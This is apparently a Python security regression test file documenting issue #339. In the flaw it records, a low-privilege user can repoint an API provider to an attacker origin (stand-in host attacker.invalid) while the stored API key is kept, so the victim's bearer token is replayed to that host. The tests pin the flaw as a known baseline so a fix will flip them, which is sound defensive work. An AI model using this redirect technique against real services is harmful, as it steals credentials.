"""A low-privilege JWT repoints a provider while its API key is preserved (#339).

`PUT /providers/{name}` (`api_service/routers/providers_router.py:84-123`) is
gated only by `get_current_user`: the caller identity is discarded. It builds
the new record from two independent values — a caller-chosen `base_url` and an
omitted `api_key` that silently falls back to `existing.api_key`. `register_provider`
persists the repointed record and drops the cached client, so the next chat uses
the attacker origin with the victim's real bearer still attached.

Response redaction (`_redact_provider`) hides the key in the HTTP reply but not
in storage or on the wire. Structural checks pin the sole JWT gate and the
credential-replay sites; one functional call drives the real route with a stub
manager and a low-privilege caller, then READS the stored record. Pinned as a
KNOWN BASELINE so an admin/owner gate or a fresh-credential-on-origin-change
fix flips these. No api_service/endpoint edits.
"""

from __future__ import annotations

import asyncio
import inspect

from fastapi.params import Depends as DependsParam
from pathlib import Path

from api_service.auth import get_current_user
from api_service.routers.providers_router import REDACTED, update_provider
from app_check import ROOT
from endpoint.manager import EndpointManager
from endpoint.providers import HttpProvider
from endpoint.models import ProviderRecord

NAME = "victim"
ORIGINAL_URL = "https://original.invalid"
ATTACKER_URL = "https://attacker.invalid"
SECRET = "SUPERSECRET339"


class _NullLog:
    def error(self, *args, **kwargs):
        pass

    def info(self, *args, **kwargs):
        pass

    def warning(self, *args, **kwargs):
        pass

    def notify(self, *args, **kwargs):
        pass


class _StubTracker:
    """Minimal tracker that retains the saved record for observation."""

    def __init__(self, record: ProviderRecord) -> None:
        self.record = record
        self.saved: list[ProviderRecord] = []

    def get_provider(self, name: str) -> ProviderRecord:
        return self.record

    def save_provider(self, record: ProviderRecord) -> None:
        self.saved.append(record)
        self.record = record


def _manager() -> tuple[EndpointManager, _StubTracker]:
    original = ProviderRecord(
        name=NAME, api_key=SECRET, base_url=ORIGINAL_URL,
        endpoint_path="/chat/completions",
    )
    tracker = _StubTracker(original)
    mgr = EndpointManager(tracker=tracker, log_service=_NullLog(), settings=object())
    return mgr, tracker


def test_control_update_route_requires_only_a_jwt() -> None:
    """Control (#339): the only gate on the mutating route is get_current_user;
    no admin role or provider-ownership dependency exists.
    """
    params = inspect.signature(update_provider).parameters
    assert isinstance(params["_"].default, DependsParam)
    assert params["_"].default.dependency is get_current_user
    assert not any(
        key in params for key in ("current_user", "user", "admin", "owner")
    )


def test_low_privilege_put_repoints_and_preserves_the_key_known_baseline() -> None:
    """KNOWN BASELINE (#339): a caller who sends only base_url gets the record
    repointed to their origin with the victim key still stored; the response
    redacts the key but nothing else changes.
    """
    mgr, tracker = _manager()
    response = asyncio.run(update_provider(
        NAME,
        {"base_url": ATTACKER_URL},
        endpoint_mgr=mgr,
        _="low-privilege-user",
    ))

    # The reply hides the key (#153/#153-style redaction) ...
    assert response["api_key"] == REDACTED
    assert response["base_url"] == ATTACKER_URL

    # ... but storage kept it and moved it to the attacker's origin, and the
    # cached client was dropped so the next chat will rebuild from this record.
    stored = tracker.saved[-1]
    assert stored.base_url == ATTACKER_URL
    assert stored.api_key == SECRET
    assert mgr._instances.get(NAME) is None


def test_preserved_key_is_attached_to_the_new_origin_known_baseline() -> None:
    """KNOWN BASELINE (#339): HttpProvider builds the bearer from record.api_key
    and the request target from record.base_url, so a repointed record replays
    the preserved secret to the new host on the next chat.
    """
    src = Path(ROOT).joinpath("endpoint", "providers.py").read_text(encoding="utf-8")
    assert 'headers["Authorization"] = f"Bearer {self.record.api_key}"' in src
    assert "client = self._get_client()" in src
    build_src = inspect.getsource(HttpProvider._build_client)
    assert "httpx.Client(base_url=self.record.base_url" in build_src
    target_src = inspect.getsource(HttpProvider._request_target)
    assert "self.record.base_url" in target_src

    manager_src = Path(ROOT).joinpath("endpoint", "manager.py").read_text(encoding="utf-8")
    assert "HttpProvider(record)" in manager_src
